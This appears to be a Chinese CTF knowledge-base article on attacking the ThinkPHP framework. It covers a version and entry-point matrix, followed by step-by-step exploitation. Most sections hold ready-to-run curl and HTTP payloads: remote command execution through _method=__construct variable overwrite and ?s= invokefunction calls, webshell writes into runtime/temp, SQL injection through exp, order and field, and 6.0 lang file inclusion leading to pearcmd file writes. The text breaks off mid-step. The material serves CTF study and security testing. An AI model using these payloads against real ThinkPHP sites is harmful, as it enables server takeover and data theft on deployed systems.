---
title: CTF Web - ThinkPHP 版本矩阵与 RCE/SQLi 利用链
categories: ["web"]
topics:
  - ThinkPHP 版本定版与入口探测
  - 5.0.x 变量覆盖 RCE
  - 5.x 兼容模式任意方法调用
  - 5.1.x SQL 注入（parseWhere/parseOrder/parseField）
  - 6.0.x 多语言 lang 文件包含
  - runtime 日志与调试泄露
signals:
  - "X-Powered-By: ThinkPHP"
  - "?s=/index/index 兼容模式可用"
  - "/index.php?s=captcha 返回验证码图片"
  - "invokefunction 报控制器不存在"
  - "think_lang cookie 或 ?lang= 改变页面语言"
  - "runtime/log 目录可直读"
  - "异常页出现 [ SQL ] 或 [ TRACE ] 段"
load_when: 目标出现 ?s= 兼容模式路由、X-Powered-By 含 ThinkPHP 或 ThinkPHP 风格异常页，需要先钉版本再选 RCE、SQL 注入或 lang 文件包含路线时。
---

# CTF Web - ThinkPHP 版本矩阵与 RCE/SQLi 利用链

> **适用版本**：ThinkPHP 3.2.x（仅作对比）、5.0.0–5.0.24、5.1.0–5.1.42、6.0.0–6.0.14、6.1.x（只写差异）
> **最后更新**：2026-12-14
> **覆盖**：版本定版手法、5.0.x 变量覆盖 RCE、5.x 兼容模式任意方法调用、5.1.x 三处 SQL 注入点、6.0.x lang 文件包含与 pearcmd 落地、调试页与 runtime 日志泄露，以及每条的失败特征
> **参考**：ThinkPHP 官方更新日志与仓库、vulhub thinkphp 环境、绿盟与天融信的漏洞分析、CVE-2018-20062 与 CVE-2019-9082 的 NVD 记录
> **边界**：PHP 语言级原语与 filter chain 见 `knowledge/web-php-tricks.md`，LFI 到 RCE 的通用链见 `knowledge/web-file-inclusion-rce.md`，filter chain 与 pearcmd 的字节级构造见 `knowledge/web-lfi-filter-chain.md`，会话文件落地见 `knowledge/web-php-session-upload-progress.md`；本文只做 ThinkPHP 的版本矩阵、入口选型与判据

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ThinkPHP 的利用面由四件事决定：**大版本**、**URL 解析模式**（`?s=` 兼容模式 / pathinfo / 强制路由）、**装了哪些官方组件**（think-captcha、lang 包、pear）、**`app_debug` 与 `runtime` 是否可直读**。这四项不钉死，后面所有 payload 都是在猜。CTF 里最常见的浪费是：拿 5.0 的 captcha 链去打 6.0，或者拿 6.0 的 lang 链去打一个 `allow_lang_list` 非空的站。

### 第一条信号：响应头与异常页

- `X-Powered-By: ThinkPHP`：3.2 及早期 5.0 会带版本号（`ThinkPHP 3.2.3`），5.1/6.0 默认只给 `ThinkPHP` 不带版本，`expose_php=Off` 或 nginx `fastcgi_hide_header` 下整头消失。**没有这个头不能否证**。
- 异常页 footer：5.x 常出现 `ThinkPHP V5.1.41 { Fast & Simple OOP PHP Framework }`，6.0 出现 `ThinkPHP V6.0.12`。这是最便宜的定版点，比 header 可靠。
- 默认欢迎页：`public/index.php` 直出 `ThinkPHP` 大字欢迎页时，说明 `public` 是 webroot 且应用未写业务路由，此时框架内部路由面几乎全开。
- 错误页文案：`页面错误！请稍后再试～`、`系统发生错误`、`控制器不存在: xxx`、`无法加载控制器:xxx` 都是 TP 家族特征；`控制器不存在` 说明走到了控制器解析，正是 `?s=` 任意方法调用链的前置状态。

### 第二条信号：路由形态四象限

用同一条路径打四种组合，把结果记成表：

```bash
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/index.php?s=/index/index'
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/index.php/index/index'
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/index.php?s=captcha'
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/public/index.php'
```

判读规则：

| 组合结果 | 推断 | 下一步 |
| --- | --- | --- |
| `?s=/index/index` 有回显，`/index/index` 404 | 兼容模式开、pathinfo 关（5.x 常见） | 全部 payload 走 `?s=` |
| 两者都 404，`/public/index.php` 200 | webroot 配错或应用在子目录 | 入口前缀改 `/public/index.php` |
| `?s=captcha` 200 且 `Content-Type: image/png` | 装了 think-captcha | 直接进 5.0.x 变量覆盖链 |
| `?s=index/\think\app/invokefunction` 报"控制器不存在" | 未开强制路由，控制器段可写类名 | 换类名继续试，或确认已被 5.0.23/5.1.31 修补 |
| `?s=` 一律 404、pathinfo 正常 | 6.0 或已关兼容模式 | 放弃 `?s=` 链，转 lang 或 SQL 注入 |

### 第三条信号：组件与配置残留

- `/runtime/log/`、`/runtime/cache/`、`/runtime/session/`、`/runtime/temp/` 能列目录或直读文件，说明 webroot 指错、`runtime` 没被 nginx 规则挡，这是后续“写马 + 直读”的落地点。
- 页面出现未替换的 `__PUBLIC__`、`__STATIC__`、`__ROOT__`，说明模板常量没解析，通常是模板编译目录不可写或配置被改，常伴随目录穿越。
- `?lang=en` 让页面文案变化、或响应里出现 `think_lang` cookie，说明多语言中间件活着——6.0.x 文件包含的前提就在这。
- 右下角出现 `think_page_trace` 面板（`app_trace=true`），等于直接送你 SQL、参数、文件路径。

## 核心知识点

### 版本 × 入口 × 利用条件 × 失败特征矩阵

这张表是全文的主干。读法是：先用 Triage 把版本钉到某一行，再照该行给请求形态，最后用"失败特征"列判断是版本不对、组件没装，还是 WAF 挡了。

| 版本区间 | 入口（URL / 参数） | 利用条件 | 成功判据 | 失败特征 | 修补版本 |
| --- | --- | --- | --- | --- | --- |
| 5.0.0–5.0.23 | `POST /index.php?s=captcha`，`_method=__construct&filter[]=system&method=get&get[]=<cmd>` | 装了 think-captcha；`var_method` 未被改 | 响应体出现命令输出 | 返回 PNG；或 500 无栈 | 5.0.24（2019-01-11） |
| 5.0.5–5.0.22 | `GET /index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id` | 未开强制路由（`url_route_must=false`） | 回显 `uid=` | `控制器不存在:app` | 5.0.23 |
| 5.1.0–5.1.30 | 同上，类名可写 `\think\App` | 同上 | 回显 `uid=` | `无法加载控制器` | 5.1.31（2018-12） |
| 5.1.x（任意小版本） | `?s=index/\think\Request/input&filter[]=system&data=id` | 上一个入口被 WAF 拦 | 回显 `uid=` | 只回显 `id` 原文 | 随 5.1.31 |
| 5.0.x / 5.1.x | `?s=index/\think\template\driver\file/write&cacheFile=x.php&content=<php>` | `runtime/temp/` 可写 | 文件落地可访问 | 404，需找 `runtime/temp/` | 随对应分支 |
| 5.1.16–5.1.22 | `?orderby[...]` 数组键可控 | 业务把数组整体传进 `order()` | `[ SQL ]` 里出现注入片段 | 查询正常、无报错 | 5.1.23（2018-08-23） |
| 5.0.x / 5.1.x 全程 | `?id[0]=exp&id[1]=and ...` | 业务把 `param()` 整体传进 `where()` | `XPATH syntax error` 回显 | 值被引号包住、报语法错 | 属设计特性，未修 |
| 6.0.1–6.0.13、5.0.x、5.1.x | `?lang=../../public/index` | `LoadLangPack` 中间件开、`allow_lang_list` 为空 | 500（被包含文件重复引导） | 200 且语言不变 | 6.0.14 / 5.1.42（2022-12） |
| 5.1.41 | 任意 `unserialize()` 落点 | 存在可控反序列化入口 | `Windows`+`Pivot` 链打通 | 对象被 `__wakeup` 截断 | 无官方 CVE 号 |

三条使用注意：

1. **CVE 编号不等于框架版本号**。CVE-2018-20062 挂在 NoneCMS 1.3、CVE-2019-9082 挂在 Open Source BMS 1.1.1，两者都是用 ThinkPHP 写的应用；NVD 文案里的 "before 3.2.4" 是应用侧版本描述，payload 却是 5.x 的 `?s=index/\think\app/invokefunction`。所以定版只能靠框架行为，CVE 号只当检索关键词。
2. **修补版本的"起点"必须看分支**。5.0 分支的 `_method` 硬校验在 5.0.24，5.1 分支的同类校验落地时间不同，所以 5.1.x 早期版本对同一 payload 仍可能有反应——遇到 5.1.x 不要因为"5.0.24 已修"就跳过。
3. **未分配 CVE 不代表不用打**。lang 文件包含的公开编号是 QVD-2022-46174（绿盟/奇安信口径），6.0.13 及以前全中；5.1.41 反序列化链至今没有官方 CVE，但链是公开的。

### 5.0.x 变量覆盖 RCE：`__construct` 覆盖链与 5.0.24 补丁

漏洞本体在 `thinkphp/library/think/Request.php` 的两个方法：`__construct($options = [])` 与 `method($method = false)`。

`__construct` 用 `property_exists()` 把传入数组的每个键写成实例属性：

```php
foreach ($options as $name => $item) {
    if (property_exists($this, $name)) {   // 只认已声明的属性，不做任何值校验
        $this->$name = $item;
    }
}
```

`method()` 在 5.0.23 及以前信任 `$_POST` 里的方法伪装参数：

```php
if (isset($_POST[Config::get('var_method')])) {          // var_method 默认 '_method'
    $this->method = strtoupper($_POST[Config::get('var_method')]);
    $this->{$this->method}($_POST);                       // 动态方法调用，方法名完全可控
}
```

于是 `_method=__construct` 让框架回头调用自己的构造函数，`$_POST` 整个数组成为"属性名 → 属性值"的字典。要同时覆盖三样东西：

- `filter[]=system`：把 `$this->filter` 从默认空值改成 `['system']`。这个属性在 `input()` 里决定对数据做什么，最终落到 `filterValue()` 的 `call_user_func($filter, $value)`。
- `method=get`：覆盖请求类型，让后续 `param()` 走到 `$this->get` 这条数据源；必须与数据源键一致（`method=get` 配 `get[]`，`method=post` 配 `post[]`），否则合并进来的是空数组，命令不会执行。
- `get[]=<cmd>`：给数据源塞一个待过滤的值，也就是最终被 `system()` 吃掉的字符串。

调用链完整走一遍：`App::exec()` 的 method 型路由分支 → `Request::param()` → 合并 `$this->get` → `input($this->param, ...)` → `getFilter()` 取到被覆盖的 `filter` → `array_walk_recursive($data, [$this, 'filterValue'], $filter)` → `call_user_func('system', '<cmd>')`。

**为什么入口常写 `?s=captcha`**：think-captcha 在 `vendor/topthink/think-captcha/src/helper.php` 里注册了 method 型路由 `captcha`，`App::exec()` 的 method 分支会直接调 `$request->param()`。这是不依赖任何业务代码、能稳定触发 `input()` 的入口。没装这个组件时，任何"业务早期调用 `param()`"的地方（登录校验、参数绑定）都能替代。

请求形态（5.0.22 / 5.0.23 实测可用的典型形态）：

```http
POST /index.php?s=captcha HTTP/1.1
Host: T
Content-Type: application/x-www-form-urlencoded
Content-Length: 66

_method=__construct&filter[]=system&method=get&get[]=id
```

早期小版本（约 5.0.13 之前）还有更短的形态，不需要 captcha 路由：`_method=__construct&method=get&filter=system&s=<cmd>`。因为 `App::run()` 在路由解析之前就会为参数绑定调用一次 `param()`，命令先执行、随后才 404；开 `app_debug` 时会出现"执行两次"的现象（`bindParams` 一次、`run()` 里再一次），这个"两次输出"反而可以当作 version 判据。

**5.0.24 的补丁**：官方 2019-01-11 的 V5.0.24 更新说明是"改进 Request 类的 method 方法"，实际改动是给 `_method` 值加 HTTP 动词白名单，只有 `GET/POST/PUT/DELETE/PATCH` 之类才允许触发 `$this->{method}($data)`，`__construct` 这种类内方法名直接被挡在门外。同一批更新在 1 月 14、15 日还有两次跟进，说明这条链在当时是持续对抗的状态。

补丁之后的残余面，按可信度排序：

1. **没真升级的站**：`X-Powered-By` 或 footer 自称 5.0.24，但 `Request.php` 还是旧版（CMS 二次开发常见，只替换了版本号常量）。
2. **自改 `var_method`**：配置了自定义伪装参数名的站，`_method` 换成别的键仍走同一段逻辑。
3. **分支差异**：5.1 分支的同类硬校验落地晚于 5.0，用 5.0 的时间线去推断 5.1.x 会误判——具体补丁号以官方 release notes 为准，实测最快。
4. **`filter` 属性的其它写入口**：`Request::filter()` 本身是公开方法，业务若把用户输入传给它（多见于"统一过滤"封装），等于自己重建了这条链。

失败特征要背下来：返回 `Content-Type: image/png` 说明路由在、覆盖没生效（版本已修或 `var_method` 被改）；返回 500 且栈里出现 `Request.php` 的 `method()`，说明版本对但参数名或数据源键错；返回 200 但页面无输出，多半是 `get[]` 写成了 `get=`，数组被拍平成字符串后 `array_walk_recursive` 不走。

### 5.x 兼容模式任意方法调用：`?s=` 直达框架内部类

未开强制路由时，`?s=` 的值按 `模块/控制器/方法` 三段解析，而控制器段允许写成完整命名空间。`App::exec()` 只做 `class_exists()` + 实例化，不校验这个类是不是应用自己的控制器，于是能调用框架内部任意类的 public 方法。PHP 类名大小写不敏感，`\think\app` 与 `\think\App` 等价，这给了绕 WAF 的现成手段。

四个高频目标：

1. `\think\app/invokefunction`（5.1 写作 `\think\App`）：方法体是 `call_user_func_array($function, $vars)`，两个参数都来自 URL，直达任意函数。
2. `\think\Request/input`：`input($data, $name, $default, $filter)`，`filter` 参数就是我们想要的 `call_user_func` 目标；相当于把变量覆盖链的效果用一次方法调用复现。
3. `\think\template\driver\file/write`：`write($cacheFile, $content)`，把内容写进模板编译目录，是最常见的"无回显落地"手段。
4. `\think\view\driver\Think/__call`：未知方法被转发到 `$this->{$method}(...$args)`，配合 `display`/`fetch` 的字符串内容参数，在 `tpl_engine_type=php` 下会走 `eval`。

```bash
# 任意函数：id / phpinfo / file_get_contents
curl -s 'http://T/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id'
curl -s 'http://T/index.php?s=index/\think\app/invokefunction&function=phpinfo&vars[0]=1'

# 过滤器即执行：WAF 拦 invokefunction 时的替代
curl -s 'http://T/index.php?s=index/\think\Request/input&filter[]=system&data=id'

# 写马：cacheFile 相对 runtime/temp/
curl -s 'http://T/index.php?s=index/\think\template\driver\file/write&cacheFile=s.php&content=<?php system($_GET[1]);?>'
```

判据与失败特征：

- `invokefunction` 成功时直接回显命令输出；返回 `控制器不存在:app` 说明解析到了控制器层但类名不被接受（已开强制路由或版本已修）。
- `Request/input` 成功时回显命令输出；只回显 `id` 原文说明 `filter` 没被采纳（`default_filter` 覆盖或 `filter` 参数名被业务过滤）。
- 写马返回 200 但访问 404，去 `/runtime/temp/_` 下找，注意 webroot 是 `public/` 时真实路径是 `/public/runtime/temp/`；`cacheFile` 写 `../` 能否穿越取决于版本对 `mkdir`/路径拼接的处理，别默认它能穿。
- 两个入口都 404 时，先确认 `?s=` 本身可用（`?s=/index/index` 有回显），再确认是不是被 5.0.23/5.1.31 修掉了：官方修复是对控制器类加了"必须继承 `think\Controller` 或属于应用命名空间"的校验，框架内部类不再能当控制器实例化。

### 5.1.x SQL 注入：parseWhere / parseOrder / parseField

ThinkPHP 5.1 的 SQL 注入几乎全部来自同一个设计：**Query 构造器接受数组，数组的键被当作字段名/表达式原样拼进 SQL**。业务只要写 `where($request->param())`、`order($request->param('orderby'))`、`field($request->param('field'))`，用户就能控制拼接位置。判断某个参数能不能打，只要问一句：它进的是 `parseValue()`（有引号与转义）还是直接字符串拼接。

**注入点一：`parseWhere` → `parseWhereItem` 的 exp 分支**

`where()` 接受两种形状：`['id' => 1]` 的简写，和 `['id' => ['>', 1]]` / `['id' => ['exp', '...']]` 的表达式写法。`parseWhereItem()` 里对 `exp` 的处理是直接拼接值、**不经过 `parseValue()`**：

```php
} elseif ('exp' == $exp) {
    $whereStr .= $key . ' ' . $val[1];      // 值原样进 SQL，引号/注释/函数全部可用
}
```

URL 形态（PHP 的 `id[0]`/`id[1]` 会解析成数组）：

```bash
# 报错注入：确认列名与库名
curl -s "http://T/index.php/index/index/index?id[0]=exp&id[1]=and%20updatexml(1,concat(0x7e,user(),0x7e),1)"
# 布尔盲注：AND 后接条件，靠页面差异判断
curl -s "http://T/index.php/index/index/index?id[0]=exp&id[1]=and%20ascii(substr(user(),1,1))%3E100"
```

同族的 `_string` / `_complex` / `_query` 特殊键走 `parseThinkWhere()`，也是裸拼，需要闭合业务原有的括号：`?id[_string]=1)%20and%20updatexml(1,concat(0x7e,user(),0x7e),1)%23`。注意 5.1.23 之后对 `#` 有过滤，注释符改 `-- -`（末尾留空格）或干脆让表达式自洽。

**注入点二：`parseOrder` 的键名**

`order()` 收数组时，键是字段位、值是 `asc/desc`。键先过 `parseKey()`：

```php
if (is_string($key) && !is_numeric($key) && !preg_match('/[,\'\"\*\(\)`.\s]/', $key)) {
    $key = '`' . $key . '`';        // 含 , ' " * ( ) ` . 空格 的键，原样返回
}
```

**这条规则本身就是注入点**：键里塞一个 `(` 或反引号，反引号包裹就被跳过，键内容原样进入 `ORDER BY`。构造规则是先打一个合法键，从 debug 页的 `[ SQL ]` 里确认 `ORDER BY` 后面是不是裸字段名，再把键换成分页表达式：

```bash
# 第一步：确认键进了 ORDER BY 且被反引号包裹
curl -s "http://T/index.php/index/index/index?orderby[id]=desc"
# 第二步：键含括号，parseKey 不再加反引号；值只允许 asc/desc，用来收尾
curl -s "http://T/index.php/index/index/index?orderby[updatexml(1,concat(0x7e,user(),0x7e),1)]=desc"
```

字符串写法（`order($request->param('orderby'))` 直接是字符串）更省事：整个字符串进 `ORDER BY`，可以直接 `?orderby=id%20desc,(select%201%20from%20(select%20sleep(3))x)` 做时间盲注。这条面在 **5.1.16–5.1.22** 上公开可用，官方更新日志 V5.1.23（2018-08-23）写着"改进 order 方法的数组方式解析，增强安全性"，补丁内容是给键加了 `)` 与 `#` 的过滤——所以新版本上仍可试其它不含这两个字符的表达式。

**注入点三：`parseField` 的字段串**

`field('id,name')` 按逗号切分后逐个 `parseKey()`。切分出来的 token 只要含括号就不会被反引号包裹，于是整段表达式进 `SELECT` 列表：

```bash
curl -s "http://T/index.php/index/index/index?field=id,updatexml(1,concat(0x7e,user(),0x7e),1)"
```

这条链的价值在于**位置**：`SELECT` 列表里的报错注入不依赖 `WHERE` 是否被正确闭合，命中率比 `order` 高。`field` 还支持 `name->nickname` 的 JSON 语法（`parseKey` 会拆 `->` 生成 `json_extract`），若业务把用户输入直接塞进 `->` 右侧，也能造出新的注入位。

**一个必须记住的结论**

5.1.41 是 5.1 分支最后一个常规功能版本（2020 年），它把历史上公开的注入点基本补齐了，但 **`exp`、`_string`、`whereRaw` 是框架的合法特性，不是漏洞**。所以"5.1.41 安全"只对框架自身的默认用法成立；业务照抄 `where($request->param())`，5.1.41 一样注入。CTF 里看到 5.1.41 反而要更仔细找业务侧的数组直传。

### 6.0.x 多语言文件包含：lang 路径构造与 pearcmd 落地

漏洞在 `think\middleware\LoadLangPack` → `Lang::detect()` → `Lang::load()` 这条链上，公开编号 QVD-2022-46174，影响 6.0.1–6.0.13 以及 5.0.x、5.1.x。前提只有一个：**多语言功能开着**（`LoadLangPack` 中间件注册、`lang.default_lang` 有值）。

`detect()` 取值不做白名单校验（`allow_lang_list` 为空时），三个投递位置按优先级：`GET['lang']`、`think-lang` 请求头、`think_lang` cookie。CTF 里 query 被 WAF 盯着时，换成 header 或 cookie 往往直接过。

路径构造是理解这条链的关键：语言包路径 = **语言目录 + `lang` 值 + `.php`**。单应用默认语言目录是 `app/lang/`，框架自带的语言包在 `vendor/topthink/framework/src/lang/`。因此：

- `lang=../../public/index` → 实际包含 `<root>/public/index.php`，2 层 `../` 就够（从 `app/lang/` 出发）。
- 多余层级无害：Linux 上 `..` 在根目录饱和，写 11 层和写 2 层结果一样。**Windows 不饱和**，层级必须精确，且分隔符要写 `\`（URL 里 `%5C`）。
- 后缀 `.php` 是框架追加的，用户控制不了。这条限制决定了落地点：**只有本身以 `.php` 结尾、或路径能被 `.php` 补全的文件才能被包含**。

判据（先确认包含这件事成立，再谈利用）：

```bash
# 存在性探测：包含 public/index.php 会重复引导，返回 500 就是命中
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/?lang=../../public/index'
```

命中后，最稳的 RCE 是 pearcmd：`pearcmd.php` 正好以 `.php` 结尾，被 include 时 `$argv` 来自 query string 的 `+` 分隔，于是可以用 `config-create` 写文件。

```http
GET /?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd&/<?=phpinfo()?>+shell.php HTTP/1.1
Host: T
```

三个前置条件缺一不可：`register_argc_argv=On`（Docker 官方 PHP 镜像默认满足，生产环境常关）、装了 pear（`pearcmd.php` 存在）、`open_basedir` 不挡 `/usr/local/lib/php`。三个都不满足时别硬打，转"上传/写入一个 `.php` 再包含"：`lang=../../upload/2026/shell`（后缀由框架补）。

失败特征分类很清晰：

- 200 且语言没变：多语言没开，或 `allow_lang_list` 非空把值挡回默认语言。
- 500 但页面是语言数组报错（`Undefined index` / `Array to string`）：路径拼到了但文件不存在，说明层级算错。
- 500 且 `failed to open stream`：路径正确、文件不存在，换落地点。
- 包含成功但空白：目标文件是 PHP 且被当作代码执行了，改用 `php://filter` 读源码的路线只在后缀可控时才成立（本漏洞下通常不成立，别浪费时间）。
- pearcmd 只回显命令行帮助：`register_argc_argv=Off`，argv 没被填。

**6.1 的差异**：6.1 起要求 PHP 8.0+，lang 修复已并入（`allow_lang_list` 与 `lang` 值校验都收紧了），同时 5.x 的 `?s=` 兼容模式在 6.1 上彻底不存在。所以 6.1 上只剩"业务侧文件包含"和 SQL 注入两类面，具体默认值以官方 release notes 为准。

### 指纹定版、调试页与 runtime 日志泄露

定版要交叉验证三条独立线索，任何一条单独都不够：

1. **footer 版本号**：`ThinkPHP V(\d+\.\d+\.\d+)` 直接给补丁号，是唯一能精确到小版本的信号。触发方式：制造一个异常（非法控制器、非法方法、类型错误），让异常页渲染出来。
2. **`?s=` 与 pathinfo 的行为**：5.x 兼容模式默认可用，6.0 已移除；同一条 URL 在 5.x/6.0 上的响应差异本身就是版本判据。
3. **`think_lang` cookie 与 `?lang=` 效果**：多语言中间件是 6.0 的默认注册项，5.1 需要显式开；能改语言说明中间件活着，直接对应 lang 文件包含的前提。

调试模式（`app_debug=true`）的判据是异常页里的段标记：`[ SQL ]` 给整条 SQL（注入时用来数引号层数、确认拼接位置）、`[ TRACE ]` 给完整调用栈和文件行号、`[ FILE ]` 给模板路径、`[ ERROR ]` 给异常类型。`app_trace=true` 则在页面右下角渲染 trace 面板，连本次请求的全部参数都列出来——等价于送你一个本地调试器。

日志泄漏是"写 + 读"两段式：

- 写：TP 默认会把请求的路由与参数写进日志。往 `param`、`cookie`、`Referer` 里塞 PHP 代码，比塞 UA 命中率高（UA 是否落盘取决于日志级别配置）。
- 读：5.0 常见 `runtime/log/YYYYMM/DD.log`，5.1/6.0 常见 `runtime/log/YYYY/MM/DD.log`。两种都要试，日期按服务器时区算，跨零点时前后两天都读。
- 组合：`runtime/session/sess_*`、`runtime/cache/*`、`runtime/temp/*.php` 只要目录可直读，就等于拿到了"源码 + 会话 + 已落地的马"。配合 `php://filter` 读 `config/database.php` 拿数据库口令，再走 `into outfile`，是无回显时最干净的提权路线。

一个容易被忽略的点：`?s=index/\think\app/invokefunction&function=phpinfo&vars[0]=1` 拿到 phpinfo 后，重点看四个值——`register_argc_argv`（决定 pearcmd 能不能用）、`allow_url_include`（决定 `data://` 能不能用）、`open_basedir`（决定能包含哪些路径）、`disable_functions`（决定命令执行还剩什么）。这四个值决定后续所有路线的可行性，比版本号更重要。

### 时效性：当前版本窗口与失效分层

| 分档 | 代表版本（年份） | 现状 | 处理动作 |
| --- | --- | --- | --- |
| 仍然成立 | 5.1.41（2020）、5.0.24 | 业务侧 `where($param)`、`exp`、`_string`、`order` 字符串直传仍必然注入；框架不会拦 | 优先打 SQL 注入，报错注入优先 |
| 条件可用 | 5.0.0–5.0.23（2018–2019） | captcha 变量覆盖链需要 think-captcha 与旧版 `Request`；5.1.x 早期同样可疑 | 先用 `?s=captcha` 探 PNG，再决定要不要投 |
| 条件可用 | 6.0.1–6.0.13（2022） | lang 文件包含需要多语言开启 + `.php` 结尾落地点 + pear/argv | 先 `?lang=../../public/index` 探 500，再选 pearcmd 或上传 |
| 窗口收窄 | 5.0.5–5.0.22 / 5.1.0–5.1.30（2018） | `?s=` 任意方法调用已被 5.0.23/5.1.31 修补，但存量站与复刻靶场仍多 | 只在 `?s=` 可用且报"控制器不存在"时才试 |
| 窗口收窄 | 5.1.16–5.1.22（2018） | `parseOrder` 键注入已被 5.1.23 过滤 `)` 与 `#` | 换不含这两个字符的表达式，或转 `exp`/`field` |
| 已失效 | 5.0.24 起（2019-01） | `_method=__construct` 被 HTTP 动词白名单挡死 | 别再拿这条链当主攻，改看业务侧注入 |
| 已失效 | 5.1.42 / 6.0.14 起（2022-12） | lang 目录穿越被白名单与值校验修复 | 6.0.14+ 上只找业务侧包含点 |
| 仅历史题 | 3.2.x（2018 前） | `where('id='.$id)`、`_string`、`comment()` 拼接，2018–2020 赛事常见 | 见 `_string` 闭合写法，现代靶场基本不出现 |

两条时间线上的坑：5.x 老站跑不动 PHP 8（`each()` 移除、动态属性废弃），所以 2024 年之后还能访问的 5.x 靶场一定是 PHP 7.x 环境，`register_argc_argv`、`allow_url_include` 这些老默认值大概率还在；反过来，跑在 PHP 8 上的站基本可以排除 5.0/5.1，直接按 6.x 处理。

## 攻击链与解题流程

### Step 1：指纹采集与版本区间判定

**目的**：把版本钉到"5.0.x / 5.1.x / 6.0.x / 6.1.x"四档之一，并确认 `?s=` 兼容模式是否可用。这一步的所有结论都要留证据（header 原文、footer 版本串、状态码），后面每一步都可能回头改判。

**命令**：

```bash
T=http://target
curl -si "$T/" | sed -n '1,20p'
curl -s  "$T/" | grep -oE 'ThinkPHP[^<]{0,30}'
curl -s -o /dev/null -w 'compat=%{http_code}\n' "$T/index.php?s=/index/index"
curl -s -o /dev/null -w 'pathinfo=%{http_code}\n' "$T/index.php/index/index"
curl -s -o /dev/null -w 'public=%{http_code}\n' "$T/public/index.php"
curl -s  "$T/index.php?s=/index/\think\app" | head -c 300
```

**失败分支**：

- 三个形态全 404：入口不在根，试 `/public/index.php`、`/admin.php`、`/index.php/admin`；再不行看 404 页是不是 TP 风格（`系统发生错误`），是则说明入口存在但路由被重写。
- footer 拿不到版本：说明异常页被自定义或 `app_debug=false`。改用 `?lang=` 行为、`?s=` 行为、`runtime` 目录特征三选二交叉判断。
- 只有 `?s=` 通、pathinfo 404：5.x 兼容模式，后续全部用 `?s=`。
- `?s=` 也 404 但 `/public/index.php` 通：webroot 配错，路径前缀整体加 `/public`。

### Step 2：入口探测（captcha / 强制路由 / 多语言）

**目的**：确定三条主链里哪条有前置条件，避免在缺组件的站上反复投无效 payload。

**命令**：

```bash
T=http://target
curl -s -o /dev/null -w 'captcha=%{http_code} type=%{content_type}\n' "$T/index.php?s=captcha"
curl -s -o /dev/null -w 'lang=%{http_code}\n' "$T/?lang=../../public/index"
curl -s -c - "$T/?lang=en" | grep -i 'set-cookie'
curl -s "$T/index.php?s=index/\think\app/invokefunction&function=phpinfo&vars[0]=1" | grep -oE 'PHP Version [0-9.]+'
```

**失败分支**：

- `captcha` 返回 404：没装 think-captcha，5.0.x 覆盖链需要换触发点（找登录接口、任何早期调 `param()` 的地方）。
- `captcha` 返回 PNG：组件在，直接进 Step 3。
- `?lang=` 返回 200 且文案不变：多语言没开或 `allow_lang_list` 非空，Step 6 的路线放弃，转 SQL 注入。
- `invokefunction` 报 `控制器不存在`：好消息，说明控制器段能被当类名解析；坏消息是要确认没被修补，换 `\think\App`、`\think\Request/input` 再试。
- phpinfo 被 `disable_functions` 拦住 `phpinfo`：改用 `vars[0]=1` 的 `phpversion()`，或直接 `system` 试命令。

### Step 3：5.0.x 变量覆盖链

**目的**：在 ≤5.0.23 且装了 captcha 的站上，用一次 POST 拿到命令执行。这是投入产出比最高的一条链，成功即回显。

**命令**：

```bash
T=http://target
curl -s -X POST "$T/index.php?s=captcha" \
  --data-urlencode '_method=__construct' \
  --data-urlencode 'filter[]=system' \
  --data-urlencode 'method=get' \
  --data-urlencode 'get[]=id'

# 无回显时换数据源（post / server / request）
curl -s -X POST "$T/index.php?s=captcha" \
  -d '_method=__construct&filter[]=system&method=post&post[]=id'
curl -s -X POST "$T/index.php?s=captcha" \
  -d '_method=__construct&filter[]=system&server[REQUEST_METHOD]=id'

# 早期小版本（约 5.0.13 之前）不需要 captcha 路由
curl -s -X POST "$T/index.php" -d '_method=__construct&method=get&filter=system&s=id'
```

**失败分支**：

- 返回 PNG：路由在、覆盖失效，版本 ≥5.0.24 或 `var_method` 被改。抓 `Request.php` 看有没有动词白名单，有就放弃这条链。
- 500 且栈里有 `method()`：版本对、参数名错。确认 `_method`、`filter`、`method`、`get` 四个键名有没有被业务中间件过滤。
- 200 但页面空白：`array_walk_recursive` 没走到你的值，检查 `get[]` 是否被 PHP 拍平成字符串（要用 `get[]=x` 而不是 `get=x`）。
- 命令执行两次：开 `app_debug` 的正常现象（`bindParams` 与 `run()` 各一次），不是 bug，别因此改 payload。

### Step 4：兼容模式任意方法调用

**目的**：在 `?s=` 可用但 captcha 链不成立的 5.x 站上，直接从框架内部类拿命令执行或写文件。

**命令**：

```bash
T=http://target
# 任意函数
curl -s "$T/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"
# 过滤器即执行（WAF 拦 invokefunction 时）
curl -s "$T/index.php?s=index/\think\Request/input&filter[]=system&data=id"
# 写马到模板编译目录
curl -s "$T/index.php?s=index/\think\template\driver\file/write&cacheFile=s.php&content=<?php system(\$_GET[1]);?>"
curl -s "$T/runtime/temp/s.php?1=id"
```

**失败分支**：

- `控制器不存在:app`：强制路由已开或版本已修。试 `\think\App`（大小写）、`%5Cthink%5CApp`（编码），仍不行转 Step 5。
- `Request/input` 只回显原文：`filter` 参数被业务覆盖，换 `vars[1][]=` 形态，或直接用 `invokefunction` 调 `call_user_func`。
- 写马 200 但 404：文件在 `runtime/temp/`，webroot 是 `public/` 时真实 URL 是 `/public/runtime/temp/s.php`；两处都试。
- 目录不可写：`runtime` 只读时改走 SQL 注入的 `into outfile`（需 `secure_file_priv` 允许），或转日志包含。

### Step 5：5.1.x SQL 注入（order / where / field 三选一）

**目的**：无 RCE 面时，用业务侧的数组直传拿数据。先确认注入点存在，再决定报错注入还是盲注。

**命令**：

```bash
T=http://target
# 1) order 键注入：先看回显 SQL 里的 ORDER BY 片段
curl -s "$T/index.php/index/index/index?orderby[id]=desc"
# 2) where 的 exp 分支：最稳的报错注入
